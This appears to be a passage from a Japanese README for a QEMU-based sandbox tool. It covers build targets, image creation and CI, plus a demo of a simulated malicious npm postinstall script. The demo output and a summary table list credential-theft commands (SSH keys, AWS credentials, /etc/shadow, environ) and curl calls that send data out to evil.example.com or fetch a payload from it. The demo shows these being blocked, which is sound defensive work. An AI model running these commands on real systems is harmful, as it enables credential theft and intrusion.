| `make install` | ホスト側バイナリを `~/.izanagi/bin` にインストール |
| `make qemu-image` | QEMU qcow2 イメージをビルド (Debian, agent + eBPF + HTTP sidecar 含む) |
| `make qemu-image-quick` | 既存の agent + eBPF + HTTP sidecar で QEMU イメージをビルド |
| `make image` | コンテナイメージをビルド (Debian) |
| `make test` | テスト実行 |
| `make lint` | clippy + fmt チェック |

### QEMU VM イメージの作成

旧イメージには公開ビルド用の root パスワードが残るため、VM を停止してイメージを退避し、
以下の手順で再作成する。新しいイメージは最終化時に root パスワードをロックし、SSH を無効化する。
検証手順は [Packer README](packer/README.md#イメージの検証) を参照する。

agent・eBPF object・HTTP sidecar を Packer で qcow2 イメージに配置する。

```bash
# フルビルド (agent + eBPF + HTTP sidecar + Packer)
make qemu-image

# 個別ビルド後にイメージ作成
make build-agent-gnu
make build-ebpf
make build-http-gnu
make qemu-image-quick

# Alpine イメージ（軽量、eBPF なし）
make qemu-image-alpine
```

### Apple Container イメージの作成

```bash
# agent を musl クロスビルドしてからイメージビルド
make build-agent
./image/build.sh --runtime container izanagi-agent/target/aarch64-unknown-linux-musl/release/izanagi-agent
```

## デモ: サプライチェーン攻撃の検知

QEMU VM サンドボックス内で悪意ある npm パッケージの postinstall スクリプトを実行し、攻撃がブロックされる様子を確認する。

```bash
bash demo/run-inline.sh
```

```
> mal@1.0.0 postinstall
> node postinstall.js

=== Supply Chain Attack Simulation ===
user: izanagi  home: /home/izanagi

[attack 1: SSH 秘密鍵の窃取]
$ cat ~/.ssh/id_rsa
cat: can't open '/home/izanagi/.ssh/id_rsa': No such file or directory
✓ BLOCKED

[attack 2: AWS クレデンシャルの窃取]
$ cat ~/.aws/credentials
cat: can't open '/home/izanagi/.aws/credentials': No such file or directory
✓ BLOCKED

[attack 3: /etc/shadow の読み取り]
$ cat /etc/shadow
cat: can't open '/etc/shadow': Permission denied
✓ BLOCKED

[attack 4: 環境変数の窃取]
$ cat /proc/self/environ | tr '\0' '\n' | head -5
✓ BLOCKED

[attack 5: 窃取データの外部送信]
$ curl -s --max-time 3 -X POST -d stolen=ssh-key http://evil.example.com/exfil
✓ BLOCKED

[attack 6: リバースシェル用ペイロードの取得]
$ curl -s --max-time 3 http://evil.example.com/payload -o /tmp/payload
✓ BLOCKED

=== Simulation Complete ===
```

| 攻撃 | 手法 | サンドボックスの防御 |
|------|------|---------------------|
| SSH 鍵窃取 | `cat ~/.ssh/id_rsa` | ENOENT (VM 内にファイルなし) |
| AWS 認証情報窃取 | `cat ~/.aws/credentials` | ENOENT |
| shadow 読み取り | `cat /etc/shadow` | EACCES (非特権ユーザー) |
| 環境変数窃取 | `cat /proc/self/environ` | ENOENT (procfs 未マウント) |
| データ外部送信 | `curl -X POST http://evil.example.com` | タイムアウト (到達不能) |
| ペイロード取得 | `curl http://evil.example.com/payload` | タイムアウト (到達不能) |

## CI

GitHub Actions で Linux (ubuntu-latest) と macOS (macos-latest) の CI を実行。

- **test**: Linux・macOS で本体をテスト（Linux は `--features landlock,ebpf`）
- **component-tests**: agent、DNS proxy、HTTP capture、common crate を個別にテスト
- **quality**: rustfmt と Clippy による静的チェック
- **dependency-review / RustSec**: PRで追加される脆弱な依存関係と既存のRust依存関係を検査
- **CodeQL / Gitleaks**: Rustコードの脆弱性とコミット内のシークレットを検査
- **Dependabot**: Cargo依存関係とGitHub Actionsを週次更新
- Rust バージョンは `1.100.0` に固定

## ライセンス

MIT
